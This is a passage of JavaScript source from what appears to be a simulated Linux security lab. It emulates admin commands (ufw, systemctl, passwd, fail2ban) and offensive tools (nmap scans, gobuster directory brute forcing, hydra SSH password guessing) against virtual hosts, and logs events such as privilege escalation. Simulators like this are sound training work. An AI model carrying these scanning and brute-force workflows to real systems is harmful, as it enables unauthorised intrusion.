      const f2 = { ...x.sh.f, u };
      x.sh.frames.push(f2);
      const d = x.sh.frames.length;
      const rc = await x.sh.exec(a[1] || "", { ...x.io, out: x.out, nested: true });
      if (x.sh.frames.length === d) x.sh.frames.pop();
      return rc;
    }
    if (a[0]) return x.sh.script(x.read(a[0]), a.slice(1), x, u);
    if (x.stdin) return x.sh.script(x.stdin, [], x, u);
    if (x.sh.quiet) return 0;
    x.sh.push(x.h, u.name, { cwd: x.sh.f.cwd, pid: x.sh.f.pid });
    if (u.uid === 0 && x.sh.frames.slice(0, -1).every((f2) => f2.h !== x.h || f2.u.uid !== 0) && x.h.name !== "tayri") {
      x.w.log(x.h, "proc", `audit: uid change ${x.sh.frames.at(-2).u.uid} -> 0 exe=/bin/${x.name}`, { type: "privesc", sev: "high", user: x.sh.frames.at(-2).u.name });
      x.w.emit("priv", { host: x.h.name, user: "root" });
    }
  });
  def("passwd", async (x) => {
    const n = x.args.find((a2) => a2[0] !== "-") || x.u.name, u = x.h.users[n];
    if (!u) throw E(`passwd: user '${n}' does not exist`);
    if (n !== x.u.name && x.u.uid !== 0) throw E("passwd: You may not view or modify password information for " + n);
    if (x.args.includes("-l")) {
      x.root();
      u.locked = true;
      x.h.syncUsers();
      x.out("passwd: password expiry information changed.\n");
      x.w.emit("user", { host: x.h.name, user: n });
      return;
    }
    const a = await x.prompt("New password: ", true);
    if (a == null) return 1;
    if (a.length < 8) throw E("BAD PASSWORD: The password is shorter than 8 characters");
    if (x.h.w.data.words?.has(a)) throw E("BAD PASSWORD: it is in a common password list");
    if (await x.prompt("Retype new password: ", true) !== a) throw E("Sorry, passwords do not match.");
    u.pass = a;
    x.h.syncUsers();
    x.out("passwd: password updated successfully\n");
    x.w.log(x.h, "auth", `passwd: password changed for ${n}`, { user: n, type: "passwd" });
    x.w.emit("user", { host: x.h.name, user: n, pass: true });
  });
  def("usermod", (x) => {
    x.root();
    const n = x.args[x.args.length - 1], u = x.h.users[n];
    if (!u) throw E(`usermod: user '${n}' does not exist`);
    if (x.args.includes("-L")) u.locked = true;
    if (x.args.includes("-U")) u.locked = false;
    const s2 = x.args.indexOf("-s");
    if (s2 >= 0) {
      u.shell = x.args[s2 + 1];
      u.nologin = /nologin|false/.test(u.shell);
    }
    x.h.syncUsers();
    x.w.log(x.h, "auth", `usermod: change user '${n}'`, { user: n, type: "usermod" });
    x.w.emit("user", { host: x.h.name, user: n });
  });
  def("userdel deluser", (x) => {
    x.root();
    const n = x.args.find((a) => a[0] !== "-");
    if (!x.h.users[n]) throw E(`userdel: user '${n}' does not exist`);
    if (n === "root") throw E("userdel: refusing to delete root");
    if (x.args.includes("-r")) x.fs.rm(x.h.users[n].home);
    delete x.h.users[n];
    x.h.procs.filter((p) => p.user === n).forEach((p) => x.h.kill(p.pid));
    x.h.syncUsers();
    x.w.log(x.h, "auth", `userdel: delete user '${n}'`, { user: n, type: "userdel" });
    x.w.emit("user", { host: x.h.name, user: n, gone: true });
  });
  def("useradd adduser", (x) => {
    x.root();
    const n = x.args[x.args.length - 1];
    if (x.h.users[n]) throw E(`useradd: user '${n}' already exists`);
    x.h.addUser(n);
    x.w.log(x.h, "auth", `useradd: new user: name=${n}`, { user: n, type: "useradd", sev: "med" });
  });
  def("ps", (x) => {
    const full = x.args.join("").match(/a|e/);
    x.out(full ? "USER         PID %CPU %MEM COMMAND\n" : "  PID CMD\n");
    x.h.procs.filter((p) => full || p.user === x.u.name).sort((a, b) => a.pid - b.pid).forEach((p) => x.out(full ? `${pad(p.user, 10)} ${lpad(p.pid, 5)} ${lpad((+p.cpu).toFixed(1), 4)} ${lpad((+p.mem).toFixed(1), 4)} ${p.cmd}
` : `${lpad(p.pid, 5)} ${p.cmd}
`));
  });
  def("top", (x) => {
    x.out(`top - ${hms(Date.now())}  Tasks: ${x.h.procs.length} total

  PID USER      %CPU %MEM COMMAND
`);
    [...x.h.procs].sort((a, b) => b.cpu - a.cpu).slice(0, 12).forEach((p) => x.out(`${lpad(p.pid, 5)} ${pad(p.user, 9)} ${lpad((+p.cpu).toFixed(1), 4)} ${lpad((+p.mem).toFixed(1), 4)} ${p.cmd}
`));
  });
  var kill1 = (x, p) => {
    if (x.u.uid !== 0 && p.user !== x.u.name) throw E(`${x.name}: (${p.pid}) - Operation not permitted`);
    if (p.pid === 1) throw E("kill: refusing to stop init");
    x.h.kill(p.pid);
    x.h.sessions = x.h.sessions.filter((s2) => s2.pid !== p.pid);
  };
  def("kill", (x) => {
    const ids = x.args.filter((a) => /^\d+$/.test(a));
    if (!ids.length) throw E("usage: kill [-9] PID");
    for (const i of ids) {
      const p = x.h.procs.find((q) => q.pid === +i);
      if (!p) throw E(`kill: (${i}) - No such process`);
      kill1(x, p);
    }
  });
  def("pkill killall", (x) => {
    const { f: f2, _ } = opt(x.args, "u");
    const M = x.h.procs.filter((p) => (f2.u ? p.user === f2.u : true) && (_.length ? (f2.f || x.name === "killall" ? p.cmd : p.cmd.split(" ")[0]).includes(_[0]) : !!f2.u) && p.pid !== 1);
    if (!M.length) return 1;
    M.forEach((p) => kill1(x, p));
  });
  def("ss netstat", (x) => {
    const all = x.args.join(""), L2 = /l/.test(all), prog = /p/.test(all);
    x.out(`${pad("State", 10)} ${pad("Local Address:Port", 24)} ${pad("Peer Address:Port", 24)}${prog ? "Process" : ""}
`);
    if (L2 || /a/.test(all)) {
      for (const s2 of Object.values(x.h.svc)) if (s2.active && s2.port) x.out(`${pad("LISTEN", 10)} ${pad(`${s2.bind}:${s2.port}`, 24)} ${pad("0.0.0.0:*", 24)}${prog ? `users:(("${s2.product.toLowerCase()}",pid=${s2.pid}))` : ""}
`);
    }
    if (!L2) for (const k of x.h.conns) x.out(`${pad("ESTAB", 10)} ${pad(k.local, 24)} ${pad(k.peer, 24)}${prog ? `users:(("${k.prog}",pid=${k.pid}))` : ""}
`);
    for (const [k] of x.w.listeners) if (L2 && x.h.ips.includes(k.split(":")[0])) x.out(`${pad("LISTEN", 10)} ${pad("0.0.0.0:" + k.split(":")[1], 24)} ${pad("0.0.0.0:*", 24)}${prog ? 'users:(("nc"))' : ""}
`);
  });
  var svcName = (h2, n = "") => {
    n = n.replace(/\.service$/, "");
    return n === "sshd" ? "ssh" : n;
  };
  def("systemctl", (x) => {
    const [act, ...r] = x.args.filter((a) => !a.startsWith("--")), n = svcName(x.h, r[0]);
    if (!act || act === "list-units") {
      for (const [k, s3] of Object.entries(x.h.svc)) x.out(`${s3.active ? c.green("\u25CF") : c.dim("\u25CB")} ${pad(k + ".service", 26)} ${pad(s3.active ? "active" : "inactive", 9)} ${s3.product} ${s3.version}
`);
      return;
    }
    if (act === "daemon-reload") return;
    const s2 = x.h.svc[n];
    if (!s2) throw E(`Unit ${n}.service could not be found.`, 5);
    if (act === "status" || act === "is-active") {
      if (act === "is-active") return x.out(s2.active ? "active\n" : "inactive\n");
      x.out(`${s2.active ? c.green("\u25CF") : c.dim("\u25CB")} ${n}.service - ${s2.product}
     Loaded: loaded (/lib/systemd/system/${n}.service; ${s2.enabled ? "enabled" : "disabled"})
     Active: ${s2.active ? c.green("active (running)") : c.red("inactive (dead)")}
${s2.active ? `   Main PID: ${s2.pid}
` : ""}`);
      return s2.active ? 0 : 3;
    }
    x.root();
    if (["start", "restart", "reload"].includes(act)) {
      if (n === "ssh" && !/^\s*Port \d+/mi.test(x.fs.read("/etc/ssh/sshd_config"))) x.err(c.dim("note: no Port line in sshd_config, using 22\n"));
      x.h.startSvc(n);
    } else if (act === "stop") x.h.stopSvc(n);
    else if (act === "enable" || act === "disable") {
      s2.enabled = act === "enable";
      if (x.args.includes("--now")) s2.enabled ? x.h.startSvc(n) : x.h.stopSvc(n);
      x.out(`${s2.enabled ? "Created" : "Removed"} symlink /etc/systemd/system/multi-user.target.wants/${n}.service
`);
    } else throw E(`Unknown command verb ${act}.`);
    x.w.log(x.h, "sys", `systemd[1]: ${act} ${n}.service`, { type: "svc" });
  });
  def("service", (x) => x.call(["systemctl", x.args[1] || "status", x.args[0]]));
  def("journalctl", (x) => {
    const { f: f2, _ } = opt(x.args, "u n");
    const S = f2.u ? { ssh: "auth", sshd: "auth", nginx: "web", fail2ban: "sys" }[f2.u] || "sys" : null;
    if (x.u.uid !== 0 && !x.u.groups.includes("adm")) throw E("Hint: You are currently not seeing messages from other users and the system. Use sudo.");
    void _;
    const L2 = x.w.events.filter((e) => e.host === x.h.name && (!S || e.source === S)).slice(-(+f2.n || 200));
    x.out(L2.map((e) => e.source === "web" ? e.msg : `${syslogDate(e.t)} ${e.host} ${e.msg}`).join("\n") + "\n");
  });
  def("crontab", (x) => {
    const { f: f2 } = opt(x.args, "u");
    const n = f2.u || x.u.name;
    if (f2.u && x.u.uid !== 0) throw E("must be privileged to use -u");
    const p = "/var/spool/cron/" + n;
    if (f2.r) {
      x.fs.rm(p);
      x.w.emit("fs", { host: x.h.name, path: p, rm: true });
      return;
    }
    if (f2.e) {
      x.io.edit?.({ host: x.h, path: p, user: x.h.users.root, fs: x.fs });
      return;
    }
    if (!x.fs.get(p)) throw E(`no crontab for ${n}`);
    x.out(x.fs.read(p));
  });
  def("df", (x) => x.out("Filesystem     Size  Used Avail Use% Mounted on\n/dev/vda1       40G   11G   27G  29% /\n"));
  def("free", (x) => x.out("               total        used        free\nMem:            3915        1204        2711\n"));
  def("ufw", (x) => {
    x.root();
    const F = x.h.fw, a = [...x.args].filter((q) => q !== "--force"), done = (m2) => {
      x.out(m2 + "\n");
      x.w.emit("fw", { host: x.h.name });
    };
    const NAMES = { ssh: 22, http: 80, https: 443, openssh: 22, "80,443": 80 };
    const rule = (act, r) => {
      r = r.filter((q) => q !== "in" && q !== "comment" && q !== "proto" && q !== "tcp");
      let from = "any", port = "any";
      for (let i = 0; i < r.length; i++) {
        if (r[i] === "from") {
          from = r[++i];
          if (from !== "any" && !isIp((from || "").split("/")[0])) throw E("ERROR: Bad source address");
        } else if (r[i] === "to") {
          if (r[i + 1] === "any") i++;
        } else if (r[i] === "port") port = r[++i];
        else {
          const t2 = r[i].toLowerCase().replace("/tcp", "");
          port = NAMES[t2] || t2;
        }
      }
      if (port !== "any" && !/^\d+$/.test(port)) throw E(`ERROR: Could not find a profile matching '${port}'`);
      return { act: act === "limit" ? "allow" : act, port: String(port), from, limit: act === "limit" };
    };
    const show2 = (r) => `${pad(r.port === "any" ? "Anywhere" : r.port, 26)} ${pad(r.limit ? "LIMIT IN" : r.act.toUpperCase() + " IN", 12)} ${r.from === "any" ? "Anywhere" : r.from}`;
    const route = (act, r) => {
      const q = { act, from: "any", to: "any", port: "any" };
      for (let i = 0; i < r.length; i++) {
        if (r[i] === "from" || r[i] === "to") {
          const k = r[i], v = r[++i];
          if (v !== "any" && !cidr(v || "")) throw E(`ERROR: Bad ${k === "from" ? "source" : "destination"} address`);
          q[k] = v;
        } else if (r[i] === "port") {
          q.port = r[++i];
          if (!/^\d+$/.test(q.port || "")) throw E("ERROR: Bad port");
        } else if (r[i] === "proto") i++;
        else throw E(`ERROR: route rules look like: ufw route allow from NETWORK to ADDRESS port PORT`);
      }
      return q;
    };
    const showR = (r) => `${pad(`${r.to === "any" ? "Anywhere" : r.to}${r.port === "any" ? "" : " " + r.port}`, 26)} ${pad(r.act.toUpperCase() + " FWD", 12)} ${r.from === "any" ? "Anywhere" : r.from}`;
    const same = (p, q) => ["act", "from", "to", "port"].every((k) => p[k] === q[k]);
    switch (a[0]) {
      case "route": {
        let v = a[1], r = a.slice(2), at = null;
        const drop = v === "delete";
        if (v === "insert") {
          at = +r[0] - 1;
          v = r[1];
          r = r.slice(2);
        } else if (drop) {
          v = r[0];
          r = r.slice(1);
        }
        if (!["allow", "deny", "reject"].includes(v)) throw E("usage: ufw route allow|deny from NETWORK to ADDRESS port PORT");
        const q = route(v, r);
        if (drop) {
          const i = F.froutes.findIndex((z) => same(z, q));
          if (i < 0) throw E("Could not delete non-existent rule");
          F.froutes.splice(i, 1);
          return done("Rule deleted");
        }
        if (F.froutes.some((z) => same(z, q))) return done("Skipping adding existing rule");
        F.froutes.splice(at ?? F.froutes.length, 0, q);
        return done("Rule added" + (F.on ? "" : ' (firewall is inactive: run "ufw enable")'));
      }
      case "enable":
        if (x.sh.f.via === "ssh" && !F.rules.some((r) => r.act === "allow" && (r.port === "22" || r.port === "any")) && F.def === "deny") x.err(c.yellow("Warning: no rule allows SSH. New SSH connections will be refused.\n"));
        if (!F.touched) F.def = "deny";
        F.on = true;
        return done("Firewall is active and enabled on system startup");
      case "disable":
        F.on = false;
        return done("Firewall stopped and disabled on system startup");
      case "reload":
        return done("Firewall reloaded");
      case "reset":
        F.rules = [];
        F.froutes = [];
        F.on = false;
        return done("Resetting all rules to installed defaults.");
      case "default":
        if (a[2] === "routed") {
          F.rdef = a[1] === "allow" ? "allow" : "deny";
          return done(`Default routed policy changed to '${F.rdef}'
(be sure to update your rules accordingly)`);
        }
        if (a[2] && a[2] !== "incoming") return done(`Default ${a[2]} policy changed to '${a[1]}'`);
        F.def = a[1] === "allow" ? "allow" : "deny";
        F.touched = true;
        return done(`Default incoming policy changed to '${F.def}'
(be sure to update your rules accordingly)`);
      case "status":
      case void 0:
        x.out(`Status: ${F.on ? c.green("active") : "inactive"}
`);
        if (F.on) {
          x.out(`Default: ${F.def} (incoming), allow (outgoing)${x.h.forward ? `, ${F.rdef} (routed)` : ""}

     To                         Action       From
     --                         ------       ----
`);
          F.rules.forEach((r, i) => x.out(`[${lpad(i + 1, 2)}] ${show2(r)}
`));
          F.froutes.forEach((r, i) => x.out(`[${lpad(F.rules.length + i + 1, 2)}] ${showR(r)}
`));
        }
        if (F.bans.size) x.out(`
Banned by fail2ban: ${[...F.bans].join(", ")}
`);
        return 0;
      case "delete": {
        const i = +a[1];
        if (i > F.rules.length && F.froutes[i - 1 - F.rules.length]) {
          F.froutes.splice(i - 1 - F.rules.length, 1);
        } else if (i) {
          if (!F.rules[i - 1]) throw E("ERROR: Could not delete non-existent rule");
          F.rules.splice(i - 1, 1);
        } else {
          const r = rule(a[1], a.slice(2));
          const k = F.rules.findIndex((q) => q.act === r.act && q.port === r.port && q.from === r.from);
          if (k < 0) throw E("Could not delete non-existent rule");
          F.rules.splice(k, 1);
        }
        return done("Rule deleted");
      }
      case "insert":
      case "prepend": {
        const ins = a[0] === "insert", r = ins ? rule(a[2], a.slice(3)) : rule(a[1], a.slice(2));
        F.rules.splice(ins ? +a[1] - 1 : 0, 0, r);
        return done("Rule inserted" + (F.on ? "" : ' (firewall is inactive: run "ufw enable")'));
      }
      case "allow":
      case "deny":
      case "reject":
      case "limit": {
        const r = rule(a[0], a.slice(1));
        const i = F.rules.findIndex((q) => q.act !== r.act && q.from === "any" && (q.port === r.port || r.port === "any"));
        F.rules.push(r);
        done("Rule added" + (F.on ? "" : ' (firewall is inactive: run "ufw enable")'));
        if (i >= 0 && r.from !== "any") x.out(c.yellow(`note: rule ${i + 1} matches first, so this new rule has no effect on port ${F.rules[i].port}.
      Rules are read top to bottom. Use: ufw insert 1 ${a.join(" ")}
`));
        return 0;
      }
      default:
        throw E("usage: ufw enable|disable|status|default|allow|deny|insert|delete");
    }
  });
  def("fail2ban-client", (x) => {
    x.root();
    if (!x.h.svc.fail2ban?.active) throw E("ERROR  Failed to access socket path: Is fail2ban running?");
    if (x.args[0] === "set" && x.args.includes("unbanip")) {
      x.h.fw.bans.delete(x.args.at(-1));
      x.w.emit("fw", {});
      return x.out("1\n");
    }
    if (x.args[0] === "set" && x.args.includes("banip")) {
      x.h.fw.bans.add(x.args.at(-1));
      x.w.emit("fw", { host: x.h.name });
      return x.out("1\n");
    }
    x.out(`Status for the jail: sshd
|- Currently failed: ${Object.values(x.h.fails).flat().length}
\`- Banned IP list: ${[...x.h.fw.bans].join(" ")}
`);
  });
  installNet({ def, opt, E });
  def("whois", (x) => {
    const r = x.w.whois?.[x.args[0]];
    if (!r) throw E(`No match for "${x.args[0] || ""}".`);
    x.out(r + "\n");
  });
  var PORTN = { 21: "ftp", 22: "ssh", 25: "smtp", 53: "domain", 80: "http", 443: "https", 445: "microsoft-ds", 3306: "mysql", 5432: "postgresql", 6379: "redis", 8080: "http-proxy", 8443: "https-alt", 31337: "Elite" };
  var COMMON = [21, 22, 23, 25, 53, 80, 110, 139, 143, 443, 445, 993, 3306, 3389, 5432, 6379, 8e3, 8080, 8443];
  def("nmap", async (x) => {
    const { f: f2, _ } = opt(x.args.flatMap((a) => /^-T\d$/.test(a) ? ["--T=" + a[2]] : /^-(sS|sT|sV|sC|sn|Pn|sU)$/.test(a) ? ["--" + a.slice(1)] : a === "-p-" ? ["--p=1-65535"] : /^-p.+/.test(a) ? ["--p=" + a.slice(2)] : a === "-p" ? ["-p"] : /^-oN$/.test(a) ? ["--oN"] : [a]), "p oN top-ports script");
    if (!_.length) throw E("usage: nmap [-sV] [-sS] [-p ports] [-T0-5] target");
    if (f2.sS && x.u.uid !== 0) throw E("You requested a scan type which requires root privileges. (try sudo)\nQUITTING!");
    const T = +(f2.T ?? 3);
    let ports = COMMON;
    if (f2.p) {
      ports = null;
      const R = String(f2.p).split(",").map((r) => {
        const [a, b] = r.split("-").map(Number);
        return [a, b || a];
      });
      if (R.some((r) => !r[0])) throw E("nmap: bad port specification");
      ports = (n) => R.some((r) => n >= r[0] && n <= r[1]);
      ports.count = R.reduce((a, r) => a + r[1] - r[0] + 1, 0);
      ports.list = R.flatMap((r) => r[1] - r[0] < 40 ? Array.from({ length: r[1] - r[0] + 1 }, (_2, i) => r[0] + i) : []);
    }
    const tgt = [];
    for (const t2 of _) {
      if (t2.includes("/")) {
        for (const h2 of Object.values(x.w.hosts)) for (const i of h2.ips) if (inCidr(i, t2)) tgt.push([i, i]);
      } else {
        const ip = x.w.resolve(t2, x.h);
        if (!ip) x.out(`Failed to resolve "${t2}".
`);
        else tgt.push([t2, ip]);
      }
    }
    let all = "";
    const out = (s2) => {
      all += strip(s2);
      x.out(s2);
    };
    out(`Starting Nmap 7.95 ( https://nmap.org ) at ${lsDate(Date.now())}
`);
    let up = 0;
    const t0 = Date.now();
    const noise = f2.sn ? 1 : { 0: 0.2, 1: 0.4, 2: 1, 3: 4, 4: 8, 5: 14 }[T] * (f2.sV || f2.A ? 1.5 : 1) * (f2.sS ? 0.6 : 1) * (ports.count > 1e3 ? 2 : 1);
    for (const [name, ip] of tgt) {
      await x.sleep({ 0: 6e3, 1: 4e3, 2: 2500, 3: 900, 4: 400, 5: 200 }[T]);
      const h2 = ip === "127.0.0.1" ? x.h : x.w.byIp(ip), src = x.h.ips.find((i) => x.w.routable(i, ip));
      if (!h2 || h2.down || h2.isolated || !src && h2 !== x.h) {
        if (!_.join().includes("/")) out(`Note: Host seems down. If it is really up, but blocking our ping probes, try -Pn
`);
        continue;
      }
      up++;
      out(`Nmap scan report for ${name}${name !== ip ? ` (${ip})` : ""}
Host is up (0.00${rand(21, 89)}s latency).
`);
      if (f2.sn) {
        out("\n");
        continue;
      }
      const cand = typeof ports === "function" ? [.../* @__PURE__ */ new Set([...ports.list, ...Object.values(h2.svc).map((s2) => s2.port).filter((p) => p && ports(p))])].sort((a, b) => a - b) : [...ports, ...f2.p ? [] : []];
      const n = typeof ports === "function" ? ports.count : 1e3;
      const list2 = [], shy = [];
      let filt = 0;
      const quiet = x.w.reach(x.h, ip, 1).state === "filtered";
      for (const p of cand) {
        const r = x.w.reach(x.h, ip, p);
        if (r.state === "open") list2.push([p, "open", r.svc]);
        else if (r.state === "filtered") {
          filt++;
          if (typeof ports === "function" && n < 20) list2.push([p, "filtered"]);
          else if (!quiet) shy.push([p, "filtered"]);
        } else if (typeof ports === "function" && n < 20) list2.push([p, "closed"]);
      }
      if (shy.length) {
        list2.push(...shy);
        list2.sort((a, b) => a[0] - b[0]);
      }
      const hidden = n - list2.length;
      if (hidden > 0) out(`Not shown: ${hidden} ${quiet ? "filtered" : "closed"} tcp ports (${quiet ? "no-response" : "reset"})
`);
      if (list2.length) {
        out(`${pad("PORT", 10)}${pad("STATE", 9)}${pad("SERVICE", 14)}${f2.sV || f2.A ? "VERSION" : ""}
`);
        for (const [p, st, s2] of list2) out(`${pad(p + "/tcp", 10)}${(st === "open" ? c.green : c.dim)(pad(st, 9))}${pad(PORTN[p] || "unknown", 14)}${(f2.sV || f2.A) && s2 ? `${s2.product} ${s2.version}` : ""}
`);
      }
      if (f2.O || f2.A) out(`OS details: ${h2.os}
`);
      out("\n");
      if (h2 !== x.h) {
        x.w.log(h2, "fw", `kernel: [UFW AUDIT] IN=eth0 SRC=${src} DST=${ip} PROTO=TCP SYN probes=${n}`, { ip: src, type: "scan", sev: noise > 3 ? "med" : "low", noise });
        for (const p of cand.slice(0, 12)) x.w.pkt({ src, dst: ip, proto: "TCP", sport: 51234, dport: p, info: `51234 \u2192 ${p} [SYN]`, data: "" });
      }
    }
    out(`Nmap done: ${_.join().includes("/") ? 256 : tgt.length} IP address${tgt.length === 1 ? "" : "es"} (${up} host${up === 1 ? "" : "s"} up) scanned in ${((Date.now() - t0) / 1e3 + 0.2).toFixed(2)} seconds
`);
    if (f2.oN && f2.oN !== true) x.write(f2.oN, all);
  });
  def("curl wget", async (x) => {
    const { f: f2, _ } = opt(x.args, "X request d data data-urlencode H header b cookie o A user-agent c m u");
    const url2 = _[0];
    if (!url2) throw E("curl: no URL specified");
    let body = f2.d ?? f2.data ?? "";
    const H2 = { "User-Agent": f2.A || f2["user-agent"] || "curl/8.9.1" };
    const D = [];
    x.args.forEach((a, i) => {
      if (a === "--data-urlencode") {
        const [k, v] = x.args[i + 1].split(/=(.*)/s);
        D.push(`${k}=${encodeURIComponent(v ?? "")}`);
      }
      if (a === "-H") {
        const [k, v] = x.args[i + 1].split(/:\s*/);
        H2[k] = v;
      }
      if (a === "-d" || a === "--data") D.push(x.args[i + 1]);
    });
    if (D.length) body = D.join("&");
    let u = url2;
    if (f2.G) {
      u += (u.includes("?") ? "&" : "?") + body;
      body = "";
    }
    const cookies = Object.fromEntries((f2.b || f2.cookie || "").split(/;\s*/).filter(Boolean).map((k) => k.split(/=(.*)/s)));
    let method = f2.X || f2.request || (body ? "POST" : f2.I ? "HEAD" : "GET"), r;
    for (let i = 0; i < 4; i++) {
      await x.sleep(120);
      r = await x.w.http(x.h, { url: u, method, body, headers: H2, cookies });
      if (f2.L && r.headers?.Location) {
        u = new URL(r.headers.Location, /^http/.test(u) ? u : "http://" + u).href;
        method = "GET";
        body = "";
        continue;
      }
      break;
    }
    if (!r.status) throw E(`curl: (7) ${r.err}`, 7);
    if (f2.i || f2.I || f2.v) x.out(`HTTP/1.1 ${r.status}
${Object.entries(r.headers).map(([k, v]) => `${c.blue(k)}: ${v}`).join("\n")}

`);
    if (f2.I) return;
    const o = f2.o || f2.O && basename(u) || x.name === "wget" && (basename(u) || "index.html");
    if (o) {
      x.write(o, r.body || "");
      x.out(`saved ${o} (${(r.body || "").length} bytes)
`);
    } else x.out((r.body || "") + (r.body?.endsWith("\n") ? "" : "\n"));
  });
  def("gobuster", async (x) => {
    const { f: f2, _ } = opt(x.args, "u w x t b");
    if (_[0] !== "dir" || !f2.u || !f2.w) throw E("usage: gobuster dir -u URL -w WORDLIST [-x php,txt]");
    const W2 = wl(x, f2.w), base = f2.u.replace(/\/$/, "");
    x.out(`===============================================================
Gobuster v3.6
[+] Url:       ${base}
[+] Wordlist:  ${f2.w} (${W2.length} words)
===============================================================
`);
    for (const w of W2) for (const e of ["", ...f2.x ? f2.x.split(",").map((q) => "." + q) : []]) {
      await x.sleep(45);
      const r = await x.w.http(x.h, { url: `${base}/${w}${e}`, headers: { "User-Agent": "gobuster/3.6" } });
      if (!r.status) throw E(`Error: ${r.err}`);
      if (r.status !== 404) x.out(`${pad("/" + w + e, 24)} (Status: ${(r.status < 300 ? c.green : c.yellow)(r.status)}) [Size: ${(r.body || "").length}]${r.headers.Location ? ` [--> ${r.headers.Location}]` : ""}
`);
    }
    x.out("===============================================================\nFinished\n");
  });
  def("hydra", async (x) => {
    const { f: f2, _ } = opt(x.args, "l L p P t s");
    let [t2, proto] = _;
    const m2 = (t2 || "").match(/^(\w+):\/\/(.+)$/);
    if (m2) {
      proto = m2[1];
      t2 = m2[2];
    }
    if (!t2 || !(f2.l || f2.L) || !(f2.p || f2.P)) throw E("usage: hydra -l USER -P WORDLIST ssh://TARGET");
    if (proto && proto !== "ssh") throw E("hydra: this lab supports the ssh module");
    const ip = x.w.resolve(t2, x.h);
    if (!ip) throw E(`hydra: could not resolve ${t2}`);
    const U = f2.L ? wl(x, f2.L) : [f2.l], P = f2.P ? wl(x, f2.P) : [f2.p];
    x.out(`Hydra v9.5 - for legal purposes only
[DATA] attacking ssh://${t2}:22/ (${U.length} user(s), ${P.length} password(s))
`);
    let got = 0, n = 0;
    outer: for (const u of U) for (const p of P) {
      await x.sleep(110);
      const r = x.w.reach(x.h, ip, 22);
      if (r.state !== "open") {
        x.out(c.red(`[ERROR] could not connect to ssh://${ip}:22 - ${r.state === "filtered" ? "Timeout: the target stopped answering you" : "Connection refused"}
`));
        return 255;
      }
      if (++n % 25 === 0) x.out(c.dim(`[STATUS] ${n} tries done
`));
      const a = r.host.sshAuth(u, { pass: p }, r.src);
      if (a.reason === "method") {
        x.out(c.red("[ERROR] target ssh://" + ip + ":22/ does not support password authentication.\n"));
        return 255;
      }
      if (a.ok) {
        r.host.procs = r.host.procs.filter((q) => q.pid !== a.pid);
        r.host.conns = r.host.conns.filter((q) => q.pid !== a.pid);
        got++;
        x.out(`[22][ssh] host: ${c.green(t2)}   login: ${c.green(u)}   password: ${c.green(p)}
`);
        if (!f2.L) break outer;
        break;
      }
    }
    x.out(`1 of 1 target completed, ${got} valid password${got === 1 ? "" : "s"} found
`);
    return got ? 0 : 1;
  });
  def("ssh", async (x) => {
    const { f: f2, _ } = opt(x.args, "i p l o");
    const [t2, ...r] = _;
    if (!t2) throw E("usage: ssh [-i key] user@host [command]");
    const [un, hn] = t2.includes("@") ? t2.split("@") : [f2.l || x.sh.f.u.name, t2];
    const ip = x.w.resolve(hn, x.h);
    if (!ip) throw E(`ssh: Could not resolve hostname ${hn}: Name or service not known`, 255);
    await x.sleep(300);
    const z = x.w.reach(x.h, ip, +(f2.p || 22));
    if (z.state !== "open") {
      if (z.state !== "closed") await x.sleep(900);
      throw E(`ssh: connect to host ${hn} port ${f2.p || 22}: ${z.state === "closed" ? "Connection refused" : z.state === "filtered" ? "Connection timed out" : "No route to host"}`, 255);
    }
    let res = null;
    const kp = f2.i ? x.path(f2.i) : x.sh.f.u.home + "/.ssh/id_ed25519", kn = x.fs.get(kp);
    if (f2.i && !kn) x.err(`Warning: Identity file ${f2.i} not accessible: No such file or directory.
`);
    if (kn) {
      if (!x.fs.can(x.u, kp, "r")) x.err(`Load key "${f2.i}": Permission denied
`);
      else if (kn.mode & 63) x.err(c.red(`@@@ WARNING: UNPROTECTED PRIVATE KEY FILE! @@@
Permissions 0${(kn.mode & 511).toString(8)} for '${kp}' are too open. This private key will be ignored.
`));
      else {
        const id = kn.content.match(/^KEY-[\w-]+$/m)?.[0];
        if (id) {
          const a = z.host.sshAuth(un, { key: id }, z.src);
          if (a.ok) res = a;
        }
      }
    }
    if (!res) {
      if (z.host.sshConf?.passwordauthentication === "no") throw E(`${un}@${hn}: Permission denied (publickey).`, 255);
      for (let i = 0; i < 3 && !res; i++) {
        const p = await x.prompt(`${un}@${hn}'s password: `, true);
        if (p == null) return 255;
        await x.sleep(300);
        const a = z.host.sshAuth(un, { pass: p }, z.src);
        if (a.ok) res = a;
        else x.err(i < 2 ? "Permission denied, please try again.\n" : `${un}@${hn}: Permission denied (publickey,password).
`);
      }
      if (!res) return 255;
    }
    if (r.length) {
      const q = await x.w.run(z.host, un, r.join(" "));
      z.host.procs = z.host.procs.filter((p) => p.pid !== res.pid);
      z.host.conns = z.host.conns.filter((p) => p.pid !== res.pid);
      x.out(q.out);
      return q.code;
    }
    if (x.sh.quiet) return 0;
    x.out(`${c.dim(`Linux ${z.host.name} 6.1.0-28-amd64 x86_64`)}
${z.host.motd ? z.host.motd + "\n" : ""}`);
    x.sh.push(z.host, un, { via: "ssh", pid: res.pid });
  });
  def("scp", async (x) => {
    const { f: f2, _ } = opt(x.args, "i P");
    if (_.length < 2) throw E("usage: scp [-i key] user@host:/remote/file localfile (or the other way round)");
    const [a, b] = _, rem = a.includes(":") ? a : b, [who, rp] = rem.split(/:(.*)/);
    const [un, hn] = who.split("@");
    const o = { v: "" };
    const sub = { ...x, out: (s2) => o.v += s2 };
    const path = rp || ".";
    const ip = x.w.resolve(hn, x.h), z = ip && x.w.reach(x.h, ip, 22);
    if (!z || z.state !== "open") throw E(`scp: could not connect to ${hn}`);
    if (a.includes(":")) {
      const cmd = [...f2.i ? ["-i", f2.i] : [], who, `cat ${path}`];
      const rc = await COMMANDS.ssh.run({ ...sub, args: cmd });
      if (rc) throw E(o.v.trim() || "scp: failed");
      const l2 = x.path(b), d = x.fs.get(l2)?.type === "d" ? b.replace(/\/$/, "") + "/" + basename(path) : b;
      x.write(d, o.v);
    } else {
      const s2 = x.read(a);
      const rc = await COMMANDS.ssh.run({ ...sub, args: [...f2.i ? ["-i", f2.i] : [], who, "pwd"] });
      if (rc) throw E("scp: failed");
      const u = z.host.users[un];
      const p = norm(path, u.home, u.home), q = z.host.fs.get(p)?.type === "d" ? p + "/" + basename(a) : p;
      if (!z.host.fs.canCreate(u, q)) throw E(`scp: ${path}: Permission denied`);
      z.host.fs.put(q, s2, { owner: un });
    }
    x.out(`${pad(basename(path), 30)} 100%  ${(o.v || "").length || ""} bytes
`);
    x.w.emit("scp", { path, host: hn });
  });
  def("nc ncat netcat", async (x) => {
